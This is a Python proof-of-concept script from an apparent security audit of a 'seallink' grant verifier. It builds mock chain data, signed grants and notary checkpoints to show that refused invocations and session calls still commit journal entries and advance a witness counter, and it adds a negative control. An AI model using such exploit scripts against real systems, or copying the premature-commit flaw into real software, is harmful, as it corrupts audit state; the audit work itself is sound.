#!/usr/bin/env python3
"""PoC for S5-NEW1 [Class I — HIGH, NEW White-Box Code Exploit]:
`_verify_backing_grant_chain` (`tools/seallink_verifier.py` L20623-20628) prematurely calls
`bg_overlay.commit()` onto the real `FencedJournal` + external CAS witness IMMEDIATELY after
Step 10d — BEFORE outer verification steps run in BOTH `admit_and_reserve` (L19772-20029:
`INVOKE_ACTION_DENIED`, `GRANT_TEXT_FORBIDDEN`, `GRANT_TARGET_UNAUTHORIZED`,
`INVOKE_CONSTRAINT_FAILED`, `QUOTA_EXCEEDED`, `INVOKE_TIME_INVALID`) AND `verify_session_open`
(L21826-21975: ward `closed_by_issuer` `WIRE_SIGNATURE`, `exp > not_after_unix` `SESSION_INVALID`,
`op="close"` on non-existent `session_id` `SESSION_INVALID`, excess `quotas` `SESSION_INVALID`).
Result: REFUSED invocations and REFUSED session-open/close calls permanently commit `log-head`
entries to `FencedJournal` and advance `external_witness["pos"]` while returning
`VerifierResult("REFUSE", ..., journal_writes=[])` — violating SPEC-06 §6(1)!
Negative control: a foreign-executor grant fails inside `_verify_backing_grant_chain` before
L20625, leaving `journal.pos == 0` and `external_witness["pos"] == 0`.
"""
from __future__ import annotations

import copy
import sys
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema must be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def kp(seed: str) -> dict:
    sk = sl.deterministic_privkey(f"poc-s5new1:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def h32(lbl: str) -> str:
    return sl.sha256(f"poc-s5new1-h:{lbl}".encode()).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def main() -> int:
    tip_h, now = 750000, 1770000000
    tip_t = now - 60
    tip_mtp = tip_t - 300
    fk, ao, ag, ex, ex_for, dv, dl, cs, rk, no, ng, nr = (
        kp(s) for s in ("f", "ao", "ag", "ex", "exf", "dv", "dl", "cs", "rk", "no", "ng", "nr")
    )
    ftx = h32("ftx")
    ch = {
        "best_header_height": tip_h,
        "blocks": {bh(h): h for h in range(tip_h - 3000, tip_h + 1)},
        "block_times": {str(h): tip_mtp - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)},
        "clock_watermark": now - 100,
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": bh(tip_h), "healthy": True},
        ],
        "credible_utc_interval": [now - 10, now + 10],
        "genesis": GENESIS, "in_ibd": False, "names": {}, "network": "main", "node_reachable": True,
        "now": now,
        "observation_bracket": {"consistent": True, "start": {"height": tip_h, "hash": bh(tip_h)}, "end": {"height": tip_h, "hash": bh(tip_h)}},
        "tip_first_sight": tip_t, "tip_hash": bh(tip_h), "tip_header_time": tip_t, "tip_height": tip_h,
        "tip_median_time_past": tip_mtp, "txindex": True,
        "txs": {ftx: {"block_hash": bh(tip_h - 2999), "block_time": tip_mtp - 2999 * 600, "confirmed_height": tip_h - 2999, "outputs": {"0": {"script_pubkey_hex": fk["p2wpkh_spk"], "value_sat": 1000000}}}},
    }

    def w_in(ptx=ftx, pv=0, ki=fk):
        return sv.make_segwit_input(ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"])

    def add_tx(txid, h, outs, inputs=None, opr=None):
        o = copy.deepcopy(outs)
        if opr is not None and "0" not in o:
            o["0"] = {"script_pubkey_hex": opr, "value_sat": 0}
        ch["txs"][txid] = {"block_hash": bh(h), "block_time": ch["block_times"][str(h)], "confirmed_height": h, "inputs": inputs or [w_in()], "outputs": o}

    def add_name(name, reg, ok, gk, extra=None):
        val = {"link": {"grant": gk["xonly"]}}
        if extra:
            val["link"].update(extra)
        rec = sv.make_name_history(name, reg, ok["owner_pol"], val, first_height=748000, update_height=749000)
        for u in rec["updates"]:
            if u.get("confirmed_height") is not None:
                u["block_hash"] = bh(u["confirmed_height"])
                u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
        ch["names"][name] = rec

    areg, nreg = {"txid": h32("areg"), "vout": 0}, {"txid": h32("nreg"), "vout": 0}
    apin = {"name": "d/alice", "registration": areg, "owner_policy": ao["owner_pol"]}
    npin = {"name": "d/notary", "registration": nreg, "owner_policy": no["owner_pol"]}
    add_name("d/alice", areg, ao, ag)
    add_name("d/notary", nreg, no, ng, {"notary": nr["xonly"]})

    # Depth-2 required_act grant with log_tracked notary checkpoint (writes log-head inside _verify_backing_grant_chain)
    rtx = h32("row-tx")
    add_tx(rtx, 749350, {"0": {"script_pubkey_hex": rk["p2wpkh_spk"], "value_sat": 1000}})
    rstx, rlk = h32("rseal"), kp("rlk")
    add_tx(rstx, 749400, {"0": {"script_pubkey_hex": ao["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": rlk["p2wpkh_spk"], "value_sat": 1000}})
    qm = [{"kind": "seallink/count", "resource": "mailbox:d/alice:primary", "unit": "messages", "window": "seconds:3600", "max": "1"}]
    caps = [{"action": "mail/send", "target": "mailbox:d/alice:primary", "where": {"to": {"in": ["bob@example.com"]}}, "quotas": qm}]
    rgp = {
        "type": "seallink-grant/1", "network": "main", "genesis": GENESIS,
        "issuer": {**apin, "role_policy": {"m": 1, "pks": [ag["xonly"]]}},
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient": {"mode": "key", "key": dv["xonly"]},
        "capabilities": caps,
        "delegate": {
            "key": dl["xonly"], "child_seal_key": cs["pk33"], "notaries": [npin], "pools": qm,
            "groups": [{
                "ranges": [{"txid": rtx, "first": 0, "count": 1, "script_policy": rk["owner_pol"]}],
                "template": {"executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient_rule": {"mode": "exact_key", "key": dv["xonly"]}, "capabilities": caps, "notary_mode": "required_act", "notary_name": "d/notary"},
            }],
        },
        "revocation": {"mode": "seal", "kind": "revocable", "construction": "W", "seal": {"txid": rstx, "vout": 0, "script_policy": ao["owner_pol"]}},
        "recent_block": bh(749500), "not_before_height": 749500, "not_after_height": 760000, "not_after_unix": now + 5000, "min_depth": 1,
    }
    rg = sl.sign_envelope(rgp, [ag["sk"]])
    rgid = sl.object_id(rgp)
    ritx = h32("ritx")
    add_tx(ritx, 749600, {}, inputs=[w_in(rstx, 1, rlk)], opr=sl.encode_opreturn(0x01, sl.signing_digest({"genesis": GENESIS, "grant_content_addr": sl.content_addr(rg), "grant_id": rgid, "type": "seallink-issuance/1"}).hex()).hex())

    cstx, clk = h32("cseal"), kp("clk")
    add_tx(cstx, 749550, {"0": {"script_pubkey_hex": cs["p2wpkh_spk"], "value_sat": 1000}, "1": {"script_pubkey_hex": clk["p2wpkh_spk"], "value_sat": 1000}})
    cgp = {
        "type": "seallink-grant/1", "network": "main", "genesis": GENESIS,
        "parent": {"grant_id": rgid, "ordinal": 1},
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "recipient": {"mode": "key", "key": dv["xonly"]},
        "capabilities": caps,
        "revocation": {"mode": "seal", "kind": "revocable", "construction": "W", "seal": {"txid": cstx, "vout": 0, "script_policy": cs["owner_pol"]}},
        "recent_block": bh(749550), "not_before_height": 749550, "not_after_height": 760000, "not_after_unix": now + 5000, "min_depth": 1,
    }
    cg = sl.sign_envelope(cgp, [dl["sk"]])
    cgid = sl.object_id(cgp)
    citx = h32("citx")
    add_tx(citx, 749650, {}, inputs=[w_in(cstx, 1, clk), w_in(rtx, 0, rk)], opr=sl.encode_opreturn(0x01, sl.signing_digest({"genesis": GENESIS, "grant_content_addr": sl.content_addr(cg), "grant_id": cgid, "type": "seallink-issuance/1"}).hex()).hex())

    gseal_tx = h32("gseal")
    add_tx(gseal_tx, 749500, {"0": {"script_pubkey_hex": no["p2wpkh_spk"], "value_sat": 10000}})
    gseal_op = {"txid": gseal_tx, "vout": 0}
    lid = sl.compute_log_id("main", GENESIS, "notary", "d/notary", nreg, gseal_op)
    na_p = {
        "type": "seallink-notary/1", "network": "main", "genesis": GENESIS,
        "notary": {**npin, "role_policy": {"m": 1, "pks": [nr["xonly"]]}},
        "act_kind": "child-within-parent", "target_sha256": cgid,
        "details": {"kind": "child-within-parent", "parent_grant_id": rgid, "child_grant_id": cgid, "ordinal": 1},
        "lifecycle": "log_tracked", "log_id": lid,
        "tip_height": 749700, "tip_hash": bh(749700), "attested_at": now - 1000,
    }
    na_env = sl.sign_envelope(na_p, [nr["sk"]])
    na_leaf = sl.log_entry_digest(0x01, sl.content_addr(na_env))
    broot, bproofs = sl.build_log_batch_root([na_leaf])
    cp1_p = {
        "type": "seallink-log-checkpoint/1", "network": "main", "genesis": GENESIS,
        "log_id": lid, "role": "notary", "issuer": {**npin, "role_policy": {"m": 1, "pks": [nr["xonly"]]}},
        "seq": 1, "genesis_seal_outpoint": gseal_op, "prev_log_outpoint": gseal_op,
        "next_log_vout": 1, "next_log_policy": no["owner_pol"],
        "batch_root": broot, "batch_count": 1, "cumulative_entries_count": 1,
        "denials_root": sl.SMT_EMPTY_ROOT, "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT, "terminal": False,
    }
    cp1 = sl.sign_envelope(cp1_p, [nr["sk"]])
    cp1_tx = h32("cp1-tx")
    add_tx(cp1_tx, 749750, {
        "0": {"script_pubkey_hex": sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(), "value_sat": 0},
        "1": {"script_pubkey_hex": no["p2wpkh_spk"], "value_sat": 10000},
    }, inputs=[w_in(gseal_tx, 0, no)])
    ch["txs"][gseal_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    log_ctx = {"batch_proof": bproofs[na_leaf], "checkpoint": cp1, "checkpoint_txid": cp1_tx, "head_checkpoint": cp1, "head_checkpoint_txid": cp1_tx, "smt_proof": sl.smt_prove({}, f"act:{sl.object_id(na_p)}|*")}

    pp = [{"grant_id": rgid, "issuance_txid": ritx}, {"grant_id": cgid, "issuance_txid": citx}]
    bundle = {"grants": [rg, cg], "notary_act": na_env, "notary_log_ctx": log_ctx}
    ecfg = {"name": "d/alice", "key": ex["xonly"], "self_hosted": True, "pin": apin}
    v = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS, enabled_modules=sv.ALL_OPTIONAL_MODULES)

    def mk_j(lbl):
        jid = h32(lbl)
        ew = {"journal_id": jid, "network": "main", "genesis": GENESIS, "pos": 0, "commitment": None, "active_write_token": 1}
        j = sv.FencedJournal(journal_id=jid, chain_scope=("main", GENESIS), write_token=1, external_witness=ew, enabled_modules=sv.ALL_OPTIONAL_MODULES)
        ew["commitment"] = j.commitment
        return j, ew

    # POSITIVE 1: admit_and_reserve REFUSE (INVOKE_CONSTRAINT_FAILED) commits log-head & advances witness!
    body = b"hi"
    inv_bad = sl.sign_envelope({
        "type": "seallink-invocation/1", "network": "main", "genesis": GENESIS,
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "action": "mail/send", "target": "mailbox:d/alice:primary",
        "arguments": {"to": "eve@evil.com", "subject": "hi", "body_sha256": sl.sha256(body).hex(), "size_bytes": str(len(body))},
        "proof_path": pp, "nonce": h32("inv-bad"), "iat": now - 100, "exp": now + 900,
    }, [dv["sk"]])
    j1, ew1 = mk_j("j1")
    r1 = v.admit_and_reserve(inv_bad, bundle, sv.ChainView(ch), j1, ecfg, raw_body_bytes=body)
    assert r1.verdict == "REFUSE" and r1.refusal_code == "INVOKE_CONSTRAINT_FAILED" and r1.journal_writes == []
    assert j1.pos == 1 and ew1["pos"] == 1 and j1.entries[0]["kind"] == "log-head"
    print(f"PASS [positive 1 — admit_and_reserve]: returned {r1.verdict} {r1.refusal_code} (journal_writes=0) YET committed log-head (j.pos={j1.pos}, ew.pos={ew1['pos']})")

    # POSITIVE 2: verify_session_open(op="close") on unknown session_id -> REFUSE SESSION_INVALID commits log-head!
    so_close_unk = sl.sign_envelope({
        "type": "seallink-session-open/1", "network": "main", "genesis": GENESIS,
        "executor": {"name": "d/alice", "key": ex["xonly"]}, "proof_path": pp,
        "op": "close", "session_id": h32("unknown-sid"), "slot_binding": "slot-1", "quotas": [],
        "nonce": h32("so-unk"), "iat": now - 100, "exp": now + 900,
    }, [dv["sk"]])
    j2, ew2 = mk_j("j2")
    r2 = v.verify_session_open(so_close_unk, bundle, sv.ChainView(ch), j2, ecfg)
    assert r2.verdict == "REFUSE" and r2.refusal_code == "SESSION_INVALID" and r2.journal_writes == []
    assert j2.pos == 1 and ew2["pos"] == 1 and j2.entries[0]["kind"] == "log-head"
    print(f"PASS [positive 2 — verify_session_open]: returned {r2.verdict} {r2.refusal_code} (journal_writes=0) YET committed log-head (j.pos={j2.pos}, ew.pos={ew2['pos']})")

    # NEGATIVE CONTROL: Refusal occurring INSIDE _verify_backing_grant_chain (missing notary_act -> NOTARY_REQUIRED)
    # discards bg_overlay cleanly with 0 mutations!
    j_neg, ew_neg = mk_j("j-neg")
    r_neg = v.admit_and_reserve(inv_bad, {"grants": [rg, cg]}, sv.ChainView(ch), j_neg, ecfg, raw_body_bytes=body)
    assert r_neg.verdict == "REFUSE" and r_neg.refusal_code == "NOTARY_REQUIRED" and j_neg.pos == 0 and ew_neg["pos"] == 0
    print(f"PASS [negative control]: refusal inside _verify_backing_grant_chain ({r_neg.refusal_code}) leaves j.pos={j_neg.pos}, ew.pos={ew_neg['pos']}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
